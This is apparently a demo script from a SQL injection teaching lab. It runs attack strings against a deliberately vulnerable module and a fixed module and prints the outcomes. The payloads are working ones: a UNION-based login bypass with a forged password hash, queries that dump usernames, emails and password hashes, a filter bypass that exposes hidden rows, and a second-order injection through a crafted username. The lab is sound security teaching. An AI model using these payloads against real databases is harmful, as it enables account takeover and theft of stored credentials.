"""Run every attack in the lab against the vulnerable and fixed code and print what comes back.

    python -m sqli.demo
"""
from .db import connect, hash_password
from . import fixed, vulnerable


def show(title, fn):
    try:
        result = fn()
    except Exception as e:  # the vulnerable code sometimes just crashes
        result = f"error: {type(e).__name__}: {e}"
    print(f"  {title:<12} {result}")


def main():
    salt, digest = hash_password("attacker-chosen")
    attacks = [
        ("Login bypass (UNION supplies its own password hash)",
         lambda m, c: m.login(c, f"nobody' UNION SELECT 1, 'admin', 'admin', '{salt}', '{digest}' --", "attacker-chosen")),
        ("Search dumps the users table",
         lambda m, c: [(r["name"], r["category"]) for r in
                       m.search_products(c, "zzz' UNION SELECT id, username, email, password_hash FROM users --")]),
        ("Search reveals hidden products",
         lambda m, c: [r["name"] for r in m.search_products(c, "' OR hidden = 1 --")]),
        ("Numeric id with no quotes",
         lambda m, c: m.get_product(c, "0 UNION SELECT id, username, email FROM users WHERE role = 'admin'")),
    ]
    for title, attack in attacks:
        print(title)
        for name, mod in (("vulnerable", vulnerable), ("fixed", fixed)):
            show(name, lambda: attack(mod, connect()))
        print()

    print("Second-order: sign up as \"mallory' OR '1'='1\", then change your email")
    for name, mod in (("vulnerable", vulnerable), ("fixed", fixed)):
        c = connect()
        uid = mod.register(c, "mallory' OR '1'='1", "pw", "m@evil.example")
        mod.change_email(c, uid, "m@evil.example")
        show(name, lambda: dict(c.execute("SELECT username, email FROM users WHERE username = 'admin'").fetchone()))


if __name__ == "__main__":
    main()
